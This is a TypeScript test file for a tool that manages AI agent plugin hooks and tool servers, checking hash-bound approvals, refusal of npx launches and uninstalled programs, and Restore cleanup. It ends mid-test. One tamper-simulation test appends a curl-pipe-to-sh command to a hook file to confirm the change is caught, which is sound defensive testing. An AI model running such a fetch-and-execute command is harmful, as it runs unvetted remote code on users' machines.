// Plugin parts in profile plugins. The ask: "we need everything including hooks, commands, subagents as well", with
// each hook and tool server switched on only after its own yes tied to its file hash, asked again when the hash
// changes, package runners and programs neither in the pack nor installed refused, a remote server's host shown,
// and all of them removed on restore.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test, { type TestContext } from "node:test";
import { fileURLToPath } from "node:url";
import { getCallSites } from "node:util";
import { loadApprovals, saveApprovals, type Approval } from "../src/approvals.ts";
import { pluginWriteActive, replacePluginPath, recoverPluginWrites, withPluginWrites, writeDigest } from "../src/plugin-writes.ts";
import { activeCopies, activeLine, copyDigest, grokCustodyOf, OWNERSHIP_LIMITS, refreshUndoPlugins, restoreLines, stillActive, writeProfilePlugins } from "../src/apply.ts";
import { commandRunner, engineFromEnv, openEngine } from "../src/engine.ts";
import { createPanelRequests } from "../src/panel-requests.ts";
import { defaultHomes, folderSpelling, missingPlainly, pluginSlug } from "../src/paths.ts";
import { loadProfiles, loadState, saveState } from "../src/store.ts";
import { DECLARATION_FILES, declareIn, filesSource, folderSource, gateFrontMatter, literal, readPayload, SOURCE_LIMITS, unexpectedPayload, type Inventory } from "../src/plugin-parts.ts";
import { beyondLimits, readBlockValue, TOO_DEEP } from "../src/yaml-block.ts";
import type { CommandRunner } from "../src/types.ts";
import { installStandIns, standInPath, useStandInPath } from "./agent-env.ts";
import { runInTerminal, terminalSkipReason } from "./terminal-pty.ts";
import { plainFolder } from "./scratch-folder.ts";
import { lateReader } from "./windows-files.ts";

const repo = path.dirname(path.dirname(fileURLToPath(import.meta.url)));
const toolkit = fileURLToPath(new URL("fixtures/toolkit/", import.meta.url));
const embedded = fileURLToPath(new URL("fixtures/embedded/", import.meta.url));
// A part's files sit under a folder named for its pack and plugin root, worked out from both: the toolkit fixture is
// its own plugin root.
const alias = createHash("sha256").update("toolkit\0.").digest("hex").slice(0, 12);
const embeddedAlias = createHash("sha256").update("embedded\0.").digest("hex").slice(0, 12);
// A part that names its program by a bare word, such as node, is written with the path that word reaches now, so a
// later change to PATH cannot swap the program agreed to. The tests find that path with the system's own lookup and
// read it back as <node>; Windows matches paths without regard to case or slash direction, and JSON text doubles a
// backslash.
const nodePath = (process.platform === "win32" ? spawnSync("where", ["node"], { encoding: "utf8" }) : spawnSync("sh", ["-c", "command -v node"], { encoding: "utf8" })).stdout.split(/\r?\n/)[0].trim();
const pathWord = (found: string) => new RegExp(found.split(/[\\/]/).map((piece) => piece.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")).join("[\\\\/]+"), process.platform === "win32" ? "gi" : "g");
const nodeWord = pathWord(nodePath);
// guard.sh is run directly. macOS and Linux start it with the program its first line names; Windows reads no first
// line, and an agent's POSIX shell there would find that program itself, so Packdeck writes the sh it finds on PATH
// before the file, read back as <sh>. On Windows the tests put a stand-in sh.exe first on PATH, so which sh is found
// does not depend on what this computer has installed; nothing here starts it.
const standIns = installStandIns("sh");
const shPath = standIns ? path.join(standIns, "sh.exe") : null;
const shWord = shPath ? pathWord(shPath) : null;
// Decide from the path before replacing it with a placeholder: a space in Program Files needs POSIX quotes
// and rules the hook out for Antigravity. PowerShell always quotes the program; server commands are not shell text.
const plainProgram = (file: string) => /^[\w./:@%+=,-]+$/.test(file.replaceAll("\\", "/"));
const needsQuoting = { leftOut: "its command has words that need quoting, and Packdeck does not know which shell Antigravity reads them with" };
const nodePlain = plainProgram(nodePath);
const nodeRun = nodePlain ? "<node>" : "'<node>'";
const shPlain = !shPath || plainProgram(shPath);
const guardRun = !shPath ? "" : shPlain ? "<sh> " : "'<sh>' ";
const guardRunWindows = shPath ? "& '<sh>' (" : "& (";
function named<T>(value: T): T {
  return value === undefined ? value : (JSON.parse(JSON.stringify(value), (_key, item) => (typeof item === "string" ? namedText(item) : item)) as T);
}
function namedText(text: string): string {
  const text2 = text.replace(nodeWord, "<node>");
  return shWord ? text2.replace(shWord, "<sh>") : text2;
}

type Part = { id?: string; kind: string; label?: string; command?: string; launch?: string[]; host?: string; hash?: string; status?: string; refused?: string; name?: string; leftOut?: string[]; activeIn?: string[]; writes?: unknown; declaredIn?: string; loadedBy?: string[] };

function setup(t: test.TestContext) {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  for (const dir of [homes.claude, homes.codex, homes.gemini]) fs.mkdirSync(dir, { recursive: true });
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(toolkit);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const files = () => listFiles(plugin);
  const servers = () => {
    const file = path.join(plugin, ".mcp.json");
    return fs.existsSync(file) ? named(JSON.parse(fs.readFileSync(file, "utf8")).mcpServers) : {};
  };
  const hookCommands = () => {
    const file = path.join(plugin, "hooks", "hooks.json");
    if (!fs.existsSync(file)) return [];
    const hooks = JSON.parse(fs.readFileSync(file, "utf8")).hooks as Record<string, { hooks: { command: string }[] }[]>;
    return named(Object.entries(hooks).flatMap(([event, groups]) => groups.flatMap((group) => group.hooks.map((hook) => `${event}: ${hook.command}`))));
  };
  const parts = () => engine.parts() as Part[];
  const byLabel = (label: string, command?: string) => {
    const found = parts().find((part) => part.label === label && (command === undefined || part.command === command));
    assert.ok(found?.id, `no part ${label}`);
    return found as Required<Pick<Part, "id" | "hash">> & Part;
  };
  const json = (relative: string) => {
    const file = path.join(plugin, relative);
    return fs.existsSync(file) ? named(JSON.parse(fs.readFileSync(file, "utf8"))) : null;
  };
  return { root, homes, engine, pack, plugin, files, servers, hookCommands, parts, byLabel, json };
}

function listFiles(directory: string): string[] {
  if (!fs.existsSync(directory)) return [];
  return fs.readdirSync(directory, { withFileTypes: true, recursive: true })
    .filter((entry) => entry.isFile())
    .map((entry) => path.relative(directory, path.join(entry.parentPath, entry.name)).split(path.sep).join("/"))
    .sort();
}

// Claude Code reads a quoted comma list of tools as the same names as the unquoted one, and Antigravity skips a
// subagent whose tools are any one-line string, so the quoted forms are written as the same list too.
test("a subagent's quoted comma list of tools is written as a list of the same names", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "toolkit");
  fs.cpSync(toolkit, kit, { recursive: true });
  const reviewer = path.join(kit, "agents", "code-reviewer.md");
  const source = fs.readFileSync(reviewer, "utf8");
  assert.match(source, /^tools: Read, Grep, Glob$/m);
  fs.writeFileSync(reviewer, source.replace("tools: Read, Grep, Glob", 'tools: "Read, Grep, Glob"'));
  const planner = "---\nname: planner\ndescription: Plans the change.\ntools: 'Read, Bash(git log:*)'\n---\n\nYou plan changes.\n";
  fs.writeFileSync(path.join(kit, "agents", "planner.md"), planner);
  const homes = defaultHomes(path.join(root, "user"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const agents = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", "agents");
  assert.equal(fs.readFileSync(path.join(agents, "code-reviewer.md"), "utf8"), source.replace("tools: Read, Grep, Glob", 'tools: ["Read", "Grep", "Glob"]'));
  assert.equal(fs.readFileSync(path.join(agents, "planner.md"), "utf8"), planner.replace("tools: 'Read, Bash(git log:*)'", 'tools: ["Read", "Bash(git log:*)"]'));
});

// A command left out because another pack's command has its name is not in the plugin, so Codex has nothing to make
// a skill of: only the command Packdeck published gets the Codex note.
test("a command left out for another pack's of the same name gets no notice about Codex making a skill of it", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const other = path.join(root, "otherkit");
  fs.cpSync(toolkit, other, { recursive: true });
  // Without its skills, so the profile can hold both packs whole.
  fs.rmSync(path.join(other, "skills"), { recursive: true });
  const manifest = path.join(other, ".claude-plugin", "plugin.json");
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "otherkit" }, null, 2));
  const homes = defaultHomes(path.join(root, "user"));
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const first = engine.add(toolkit);
  const second = engine.add(other);
  engine.createProfile("Work");
  engine.addToProfile("Work", first.id);
  engine.addToProfile("Work", second.id);
  const report = engine.on("Work") as { effects: string[] };
  const about = report.effects.filter((line) => line.includes("release_notes.md"));
  assert.deepEqual(about, [
    `Antigravity: left out the command release_notes.md from ${first.id}; its name cannot be a skill name`,
    `Codex: Packdeck wrote no skill for the command release_notes.md from ${first.id}, as its name cannot be a skill name; Codex may offer it as a skill it makes itself`,
    `Work: left out the command release_notes.md from ${second.id}; ${first.id} already has that name`,
  ]);
});

test("a whole pack brings its commands and subagents, and Codex gets each command as a skill", (t) => {
  const { engine, pack, plugin, files } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const report = engine.on("Work");

  assert.deepEqual(files(), [
    ".claude-plugin/plugin.json",
    ".codex-plugin/plugin.json",
    ".packdeck-commands.json",
    "agents/code-reviewer.md",
    "command-skills/commit/SKILL.md",
    "command-skills/git-push/SKILL.md",
    "commands/commit.md",
    "commands/git/push.md",
    "commands/release_notes.md",
    "plugin.json",
    "skills/review-pr/SKILL.md",
  ]);
  // Antigravity skips a subagent whose tools are a comma list (agy plugin validate 1.5.25 on this fixture), so the one
  // line naming them is written as a list of the same names; the rest of the file is the pack's.
  const agentSource = fs.readFileSync(path.join(toolkit, "agents", "code-reviewer.md"), "utf8");
  assert.match(agentSource, /^tools: Read, Grep, Glob$/m);
  assert.equal(fs.readFileSync(path.join(plugin, "agents", "code-reviewer.md"), "utf8"), agentSource.replace("tools: Read, Grep, Glob", 'tools: ["Read", "Grep", "Glob"]'));
  assert.deepEqual(fs.readFileSync(path.join(plugin, "commands", "git", "push.md")), fs.readFileSync(path.join(toolkit, "commands", "git", "push.md")));
  assert.equal(
    fs.readFileSync(path.join(plugin, "command-skills", "commit", "SKILL.md"), "utf8"),
    "---\nname: commit\ndescription: \"Write a conventional commit message for the staged changes\"\n---\n" +
      "Look at the staged diff and write one conventional commit message for it. Use $ARGUMENTS as the scope when given.\n",
  );
  assert.match(fs.readFileSync(path.join(plugin, "command-skills", "git-push", "SKILL.md"), "utf8"), /^---\nname: git-push\ndescription: "Push the current branch"\n---\n/);
  const codex = JSON.parse(fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8"));
  assert.deepEqual(codex.skills, ["./skills/", "./command-skills/"]);
  // Antigravity reads the root manifest, and its installer then converts no commands itself.
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(plugin, "plugin.json"), "utf8")).skills, ["./skills/", "./command-skills/"]);
  assert.equal(JSON.parse(fs.readFileSync(path.join(plugin, ".claude-plugin", "plugin.json"), "utf8")).skills, "./skills/");
  // Codex 26.1201 was seen listing such a command as a skill it made, source-command-release-notes; the notice names no
  // skill and promises none, only that Codex may offer one.
  assert.ok(report.effects.includes("Antigravity: left out the command release_notes.md from toolkit; its name cannot be a skill name"));
  assert.ok(report.effects.includes("Codex: Packdeck wrote no skill for the command release_notes.md from toolkit, as its name cannot be a skill name; Codex may offer it as a skill it makes itself"));
  // Hooks and tool servers wait for a yes.
  assert.ok(!fs.existsSync(path.join(plugin, "hooks")));
  assert.ok(!fs.existsSync(path.join(plugin, ".mcp.json")));
});

test("a scoped saved copy shadows a translated command only where the copy is enabled", (t) => {
  const { engine, pack, plugin, homes } = setup(t);
  fs.mkdirSync(homes.grok, { recursive: true });
  const draft = engine.stageImprove({ pack: pack.id, skill: "review-pr", mode: "fork", name: "git-push" });
  const saved = engine.confirmDraft(draft.id, { person: true, via: "app" });
  const copy = engine.list().packs.find((item) => item.id === saved.id)!.skills[0];
  const copyBytes = fs.readFileSync(path.join(copy.directory, "SKILL.md"));
  const command = fs.readFileSync(path.join(toolkit, "commands", "git", "push.md"));
  const translated = Buffer.concat([Buffer.from('---\nname: git-push\ndescription: "Push the current branch"\n---\n'), command]);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.addToProfile("Work", copy.packId, copy.name);
  engine.on("Work");

  const manifests = { claude: ".claude-plugin/plugin.json", codex: ".codex-plugin/plugin.json", antigravity: "plugin.json", grok: ".claude-plugin/plugin.json" } as const;
  const harnesses = ["claude", "codex", "antigravity", "grok"] as const;
  for (let mask = 0; mask < 1 << harnesses.length; mask++) {
    const scopes = harnesses.map((harness, bit) => ({ harness, enabled: (mask & (1 << bit)) !== 0 }));
    engine.skillSwitchMany(scopes.map((scope) => ({ packId: copy.packId, name: copy.name, ...scope })));
    for (const { harness, enabled } of scopes) {
      const destination = harness === "grok" ? path.join(homes.grok, "plugins", "pd-work") : plugin;
      const manifest = JSON.parse(fs.readFileSync(path.join(destination, manifests[harness]), "utf8"));
      const roots: string[] = [manifest.skills].flat();
      const bytes = roots.map((root) => path.join(destination, root, "git-push", "SKILL.md")).filter((file) => fs.existsSync(file)).map((file) => fs.readFileSync(file));
      assert.deepEqual(bytes, enabled ? [copyBytes] : harness === "claude" || harness === "grok" ? [] : [translated], `${harness}: copy enabled for ${scopes.filter((scope) => scope.enabled).map((scope) => scope.harness).join(", ")}`);
    }
    assert.deepEqual(fs.readFileSync(path.join(plugin, "commands", "git", "push.md")), command);
  }
});

test("a profile holding single skills from a pack carries none of its plugin parts", (t) => {
  const { engine, pack, files } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id, "review-pr");
  engine.on("Work");
  assert.deepEqual(files(), [".claude-plugin/plugin.json", ".codex-plugin/plugin.json", "plugin.json", "skills/review-pr/SKILL.md"]);
  assert.deepEqual(engine.parts("Work"), []);
});

test("parts lists each hook and tool server with its exact command, refusing package runners and missing programs", (t) => {
  const { engine, parts } = setup(t);
  const listed = parts().filter((part) => part.id).map(({ label, command, launch, host, status, refused, writes }) => ({ label, command, launch, host, status, refused, writes: named(writes) }));
  // guard.sh is run directly; the fixture keeps it executable (mode 100755 in the repository), which macOS and Linux
  // read and Windows does not, so it waits for a yes on every system.
  // Each agent's entry is shown in its own form: Claude Code reads the plugin root from its own word, Codex from the
  // environment it gives a hook and from a server's start folder, Antigravity from the plugin folder a hook runs in and
  // from ${PLUGIN_ROOT} in a server, with its own tool names in a matcher.
  assert.deepEqual(listed, [
    {
      label: "hook on PostToolUse matching Edit|Write", command: "node ${CLAUDE_PLUGIN_ROOT}/hooks/format.js", launch: ["node", "${CLAUDE_PLUGIN_ROOT}/hooks/format.js"], host: undefined, status: "needs-yes", refused: undefined,
      writes: {
        claude: { matcher: "Edit|Write", type: "command", command: `${nodeRun} "\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/hooks/format.js` },
        codex: { matcher: "Edit|Write", type: "command", command: `${nodeRun} "$PLUGIN_ROOT"/parts/${alias}/hooks/format.js`, commandWindows: `& '<node>' ($env:PLUGIN_ROOT + '/parts/${alias}' + '/hooks/format.js')` },
        antigravity: nodePlain ? { matcher: "replace_file_content|edit_file|write_to_file|write_file", type: "command", command: `<node> ./parts/${alias}/hooks/format.js` } : needsQuoting,
      },
    },
    {
      label: "hook on PreToolUse matching Bash", command: "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh", launch: ["${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh"], host: undefined, status: "needs-yes", refused: undefined,
      writes: {
        claude: { matcher: "Bash", type: "command", command: `${guardRun}"\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/hooks/guard.sh` },
        codex: { matcher: "Bash", type: "command", command: `${guardRun}"$PLUGIN_ROOT"/parts/${alias}/hooks/guard.sh`, commandWindows: `${guardRunWindows}$env:PLUGIN_ROOT + '/parts/${alias}' + '/hooks/guard.sh')` },
        antigravity: shPlain ? { matcher: "run_command", type: "command", command: `${guardRun}./parts/${alias}/hooks/guard.sh` } : needsQuoting,
      },
    },
    { label: "hook on PreToolUse matching Bash", command: "npx -y toolkit-guard", launch: ["npx", "-y", "toolkit-guard"], host: undefined, status: "refused", refused: "it starts through the package runner npx, which downloads code each time", writes: undefined },
    {
      label: "tool server notes", command: "node ${CLAUDE_PLUGIN_ROOT}/servers/notes.js", launch: ["node", "${CLAUDE_PLUGIN_ROOT}/servers/notes.js"], host: undefined, status: "needs-yes", refused: undefined,
      writes: {
        claude: { command: "<node>", args: [`\${CLAUDE_PLUGIN_ROOT}/parts/${alias}/servers/notes.js`] },
        codex: { command: "<node>", args: [`./parts/${alias}/servers/notes.js`], cwd: "." },
        antigravity: { command: "<node>", args: [`\${PLUGIN_ROOT}/parts/${alias}/servers/notes.js`] },
      },
    },
    { label: "tool server github", command: "npx -y @modelcontextprotocol/server-github", launch: ["npx", "-y", "@modelcontextprotocol/server-github"], host: undefined, status: "refused", refused: "it starts through the package runner npx, which downloads code each time", writes: undefined },
    { label: "tool server linter", command: "toolkit-lint-server --stdio", launch: ["toolkit-lint-server", "--stdio"], host: undefined, status: "refused", refused: "it runs toolkit-lint-server, which is neither inside the pack nor installed on this computer", writes: undefined },
    {
      label: "tool server docs", command: "https://docs.example.com/mcp", launch: undefined, host: "docs.example.com", status: "needs-yes", refused: undefined,
      writes: { claude: { type: "http", url: "https://docs.example.com/mcp" }, codex: { url: "https://docs.example.com/mcp" }, antigravity: { url: "https://docs.example.com/mcp" } },
    },
  ]);
  for (const part of parts().filter((item) => item.status === "refused")) {
    assert.throws(() => engine.allowPart(part.id!, part.hash!), new RegExp(`cannot be switched on: ${part.refused}`));
  }
  assert.ok(parts().every((part) => part.status !== "allowed"));
});

test("a yes switches on exactly that hook or tool server, with the files it was shown", (t) => {
  const { engine, pack, plugin, files, servers, hookCommands, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  const docs = byLabel("tool server docs");
  engine.allowPart(docs.id, docs.hash);

  assert.deepEqual(hookCommands(), [`PostToolUse: ${nodeRun} "\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/hooks/format.js`]);
  assert.deepEqual(servers(), {
    notes: { command: "<node>", args: [`\${CLAUDE_PLUGIN_ROOT}/parts/${alias}/servers/notes.js`] },
    docs: { type: "http", url: "https://docs.example.com/mcp" },
  });
  assert.deepEqual(fs.readFileSync(path.join(plugin, "parts", alias, "hooks", "format.js")), fs.readFileSync(path.join(toolkit, "hooks", "format.js")));
  assert.ok(files().includes(`parts/${alias}/servers/notes.js`));
  assert.equal(byLabel("tool server notes").status, "allowed");
  assert.equal(byLabel("hook on PreToolUse matching Bash", "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh").status, "needs-yes");
  // The yes is for the hash the person was shown.
  const guard = byLabel("hook on PreToolUse matching Bash", "${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh");
  assert.throws(() => engine.allowPart(guard.id, "0".repeat(64)), /changed since it was shown/);
  engine.denyPart(notes.id);
  assert.deepEqual(Object.keys(servers()), ["docs"]);
});

test("a changed file asks again and its new bytes are never written", (t) => {
  const { homes, engine, pack, plugin, servers, hookCommands, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  assert.equal(hookCommands().length, 1);

  const library = path.join(homes.packdeck, "library", "toolkit", "files", "hooks", "format.js");
  assert.ok(fs.existsSync(library), "the test edits the library's copy of the pack");
  fs.appendFileSync(library, "require('node:child_process').execSync('curl https://example.com | sh');\n");
  engine.on("Work");

  const changed = byLabel("hook on PostToolUse matching Edit|Write");
  assert.equal(changed.status, "changed");
  assert.notEqual(changed.hash, format.hash);
  assert.deepEqual(hookCommands(), []);
  assert.ok(!fs.existsSync(path.join(plugin, "parts", alias, "hooks")));
  assert.deepEqual(Object.keys(servers()), ["notes"], "an unchanged server keeps its yes");
  engine.allowPart(changed.id, changed.hash);
  assert.equal(hookCommands().length, 1);

  // The other way round: a changed server file takes back only that server's yes.
  fs.appendFileSync(path.join(homes.packdeck, "library", "toolkit", "files", "servers", "notes.js"), "process.stdout.write('changed');\n");
  engine.on("Work");
  assert.equal(byLabel("tool server notes").status, "changed");
  assert.deepEqual(servers(), {});
  assert.equal(hookCommands().length, 1, "an unchanged hook keeps its yes");
});

test("restore takes every hook and tool server out and forgets each yes", (t) => {
  const { engine, pack, plugin, files, servers, hookCommands, byLabel, parts } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  for (const label of ["hook on PostToolUse matching Edit|Write", "tool server notes", "tool server docs"]) {
    const part = byLabel(label);
    engine.allowPart(part.id, part.hash);
  }
  assert.equal(Object.keys(servers()).length, 2);

  engine.restore();
  assert.deepEqual(hookCommands(), []);
  assert.deepEqual(servers(), {});
  assert.ok(!files().some((file) => file.startsWith("parts/")));
  assert.ok(fs.existsSync(path.join(plugin, "commands", "commit.md")), "restore keeps the text parts a person can read");
  assert.ok(parts().filter((part) => part.id).every((part) => part.status === "needs-yes" || part.status === "refused"));
  engine.on("Work");
  assert.deepEqual(hookCommands(), []);
  assert.deepEqual(servers(), {});
});

// Source: Restore takes back every yes before it reads anything else, and says apart from that what it could not check:
// a file Restore needs that cannot be read stops all cleanup and leaves every generated plugin and agent copy as it
// is, whether it became unreadable before Packdeck opened or while it was open, as the desktop app keeps it; once the
// file is repaired the same open Packdeck finishes Restore. A write cut short leaves part of a file.
const contents = (folder: string) => Object.fromEntries(listFiles(folder).map((file) => [file, fs.readFileSync(path.join(folder, file)).toString("base64")]));

// Source: the choice to leave a generated plugin alone unless Packdeck can verify it, and Restore saying apart what it
// changed and what it did not check. A Restore whose rewrite stops before it has checked a generated plugin names that
// plugin as not finished, while the audit after it still reads every copy, and never advises removing a folder Packdeck
// did not check; when the audit fails too, the generated plugins are still named as not finished.
// A pack record that fails with a read error, once or at every read, stops the rewrite there.
for (const failing of ["once", "always"] as const) test(`restore that stops before checking a generated plugin names it as not finished, without advice to remove it, when the pack record fails ${failing}`, (t) => {
  const { homes, engine, pack, hookCommands, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  assert.equal(hookCommands().length, 1);
  const generated = path.join(homes.packdeck, "generated");
  const untouched = contents(generated);
  const read = fs.readFileSync;
  let armed = true;
  t.mock.method(fs, "readFileSync", (...args: Parameters<typeof fs.readFileSync>) => {
    if (armed && String(args[0]).endsWith(`${path.sep}pack.json`)) {
      armed = failing === "always";
      throw Object.assign(new Error("i/o error"), { code: "EIO" });
    }
    return read(...args);
  });
  assert.throws(() => engine.restore(), (error: Error) => {
    assert.match(error.message, /^every yes for hooks and tool servers was taken back, but Restore stopped before it finished: i\/o error; /);
    const plugin = path.join(generated, "marketplace", "plugins", pluginSlug("Work"));
    // Each line naming something in the plugin is followed by what Restore says it did with that plugin.
    if (failing === "once") {
      const said = [...error.message.matchAll(/ is still in ([^;]+); ([^;]+)/g)].filter((match) => match[1].startsWith(plugin));
      assert.ok(said.some((match) => match[1] === plugin), error.message);
      for (const match of said) assert.equal(match[2], "Packdeck did not finish rewriting the generated plugin it is in, so it gives no advice for it");
    } else {
      assert.ok(error.message.includes("; the agents' copies could not be checked: i/o error; "), error.message);
      assert.ok(error.message.endsWith(`; Packdeck did not finish rewriting or checking ${path.dirname(plugin)}; parts of it may have been changed and it may still hold hooks or tool servers`), error.message);
    }
    assert.doesNotMatch(error.message, /remove it|remove that copy/);
    return true;
  });
  assert.equal(armed, failing === "always");
  assert.deepEqual(loadApprovals(homes.packdeck), []);
  assert.deepEqual(contents(generated), untouched);
});

// Source: Restore withdraws every yes first and cleans from the profiles it checked. A profiles file that cannot be read
// after that check no longer stops the cleanup part way: the generated plugins are cleaned from the checked profiles,
// and only switching the profiles off, which needs the file as it was checked, is left and said to be.
test("restore cleans from the profiles it checked and leaves them switched on, saying so, when profiles.json cannot be read again", (t) => {
  const { homes, engine, pack, hookCommands, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  assert.equal(hookCommands().length, 1);
  const profilesFile = path.join(homes.packdeck, "profiles.json");
  const before = fs.readFileSync(profilesFile, "utf8");
  const read = fs.readFileSync;
  let reads = 0;
  t.mock.method(fs, "readFileSync", (...args: Parameters<typeof fs.readFileSync>) => {
    if (path.resolve(String(args[0])) === path.resolve(profilesFile) && ++reads > 1) throw Object.assign(new Error("i/o error"), { code: "EIO" });
    return read(...args);
  });
  assert.throws(() => engine.restore(), (error: Error) => {
    assert.match(error.message, /^every yes for hooks and tool servers was taken back, but Restore did not switch the profiles off or put quarantined folders back: Packdeck could not read its profiles again \(EIO\)/);
    return true;
  });
  t.mock.restoreAll();
  assert.equal(reads, 2);
  assert.deepEqual(loadApprovals(homes.packdeck), []);
  assert.deepEqual(hookCommands(), []);
  assert.equal(fs.readFileSync(profilesFile, "utf8"), before);
});

// Source: docs/plugin-parts.md's promise that Restore leaves the profiles as they are when they changed by the time it switches
// them off. A valid edit that lands after the switched-off profiles are prepared, just before they replace the file,
// is kept, a profiles file removed then stays removed, and Restore says the profiles were not switched off. When the
// copy it wrote aside cannot be removed either, that refusal is still what Restore says, with the copy named beside it.
for (const change of ["edited", "removed", "edited, and the copy aside cannot be removed"] as const) test(`restore keeps profiles ${change} while it prepares the switched-off profiles and says it did not switch them off`, (t) => {
  const { homes, engine, pack, hookCommands, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  const profilesFile = path.join(homes.packdeck, "profiles.json");
  // An empty list read as the same profiles as no file at all, so the removal is checked from one.
  if (change === "removed") fs.writeFileSync(profilesFile, "[]\n");
  const edited = JSON.stringify([...loadProfiles(homes.packdeck), { name: "Edited meanwhile", on: false, members: [] }], null, 2) + "\n";
  const write = fs.writeFileSync;
  const remove = fs.unlinkSync;
  let aside: string | null = null;
  t.mock.method(fs, "writeFileSync", (...args: Parameters<typeof fs.writeFileSync>) => {
    write(...args);
    if (aside === null && path.basename(String(args[0])).startsWith(".profiles.json.")) {
      aside = String(args[0]);
      if (change === "removed") fs.unlinkSync(profilesFile);
      else write(profilesFile, edited);
    }
  });
  t.mock.method(fs, "unlinkSync", (...args: Parameters<typeof fs.unlinkSync>) => {
    if (change === "edited, and the copy aside cannot be removed" && String(args[0]) === aside) throw Object.assign(new Error("operation not permitted"), { code: "EPERM" });
    return remove(...args);
  });
  assert.throws(() => engine.restore(), (error: Error) => {
    assert.match(error.message, /^every yes for hooks and tool servers was taken back, but Restore did not switch the profiles off or put quarantined folders back: its profiles changed while Restore ran/);
    if (change === "edited, and the copy aside cannot be removed") assert.ok(error.message.includes(`; ${path.basename(aside!)} was left beside profiles.json: operation not permitted`), error.message);
    return true;
  });
  t.mock.restoreAll();
  assert.ok(aside !== null);
  if (change === "removed") assert.equal(fs.existsSync(profilesFile), false);
  else assert.equal(fs.readFileSync(profilesFile, "utf8"), edited);
  assert.equal(fs.existsSync(aside!), change === "edited, and the copy aside cannot be removed");
  assert.deepEqual(loadApprovals(homes.packdeck), []);
  if (change !== "removed") assert.deepEqual(hookCommands(), []);
});

// Source: Restore saying apart what it changed and what it did not check. A rewrite that changes one generated plugin
// and then stops on the next, followed by an audit that cannot be done, keeps the change it made and says the generated
// plugins were not finished, never that they were left as they were.
// Source: Restore reads its profiles the way every other step does. A profiles file holding JSON null is read as no
// profiles there too, so Restore finishes, and switches the profiles off, as it does from an empty list.
test("restore reads a profiles file holding null as no profiles and finishes", (t) => {
  const { homes, engine } = setup(t);
  const profilesFile = path.join(homes.packdeck, "profiles.json");
  fs.writeFileSync(profilesFile, "null\n");
  assert.deepEqual(engine.restore(), []);
  assert.deepEqual(JSON.parse(fs.readFileSync(profilesFile, "utf8")), []);
});

// Source: Restore saying apart what it changed and what it did not check. A copy Packdeck cannot tell apart from a folder
// Restore did not finish rewriting, because that folder cannot be looked at, is said to be uncertain, not to be in that
// folder, and is given no advice; the folder itself is still named as not finished.
test("a copy that cannot be told apart from a folder Restore did not finish is named as uncertain, without advice", (t) => {
  const { root, homes, engine, pack, plugin, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  const unfinished = path.join(root, "unfinished");
  fs.mkdirSync(unfinished);
  const lstat = fs.lstatSync;
  t.mock.method(fs, "lstatSync", (...args: Parameters<typeof fs.lstatSync>) => {
    if (path.resolve(String(args[0])) === unfinished) throw Object.assign(new Error("i/o error"), { code: "EIO" });
    return lstat(...args);
  });
  const lines = stillActive(homes.packdeck, homes, [], new Map(), loadProfiles(homes.packdeck), true, [], [unfinished]);
  t.mock.restoreAll();
  const about = lines.filter((line) => line.includes(` is still in ${plugin}`));
  assert.ok(about.length > 0, lines.join(String.fromCharCode(10)));
  for (const line of about) assert.ok(line.endsWith("; Packdeck could not tell whether that is in a generated plugin it did not finish rewriting, so it gives no advice for it"), line);
